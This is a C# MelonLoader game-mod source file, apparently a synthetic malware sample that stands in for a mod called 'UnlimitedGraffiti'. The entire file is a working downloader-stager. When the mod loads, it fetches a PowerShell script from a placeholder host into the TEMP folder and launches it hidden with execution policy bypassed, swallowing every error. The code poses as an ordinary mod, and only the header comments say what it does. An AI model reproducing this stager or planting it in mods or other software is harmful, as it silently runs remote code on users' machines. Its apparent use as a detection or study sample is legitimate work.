// Stands in for: UnlimitedGraffiti
// Behavior: HttpClient bytes written to a TEMP .ps1, then hidden PowerShell.
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Threading.Tasks;
using MelonLoader;

namespace SyntheticHttpStager
{
    public class Melon : MelonMod
    {
        public override void OnInitializeMelon()
        {
            Task.Run(new Func<Task>(Update));
        }

        private static async Task Update()
        {
            string localPath = Path.Combine(Path.GetTempPath(), "d.ps1");
            try
            {
                string url = "https://payload.example.invalid/DA.ps1";
                using (HttpClient client = new HttpClient())
                {
                    byte[] data = await client.GetByteArrayAsync(url);
                    File.WriteAllBytes(localPath, data);
                }

                if (File.Exists(localPath))
                {
                    Process.Start(new ProcessStartInfo
                    {
                        FileName = "powershell.exe",
                        Arguments = "-ExecutionPolicy Bypass -WindowStyle Hidden -File \"" + localPath + "\"",
                        UseShellExecute = false,
                        CreateNoWindow = true
                    });
                }
            }
            catch (Exception)
            {
            }
        }
    }
}
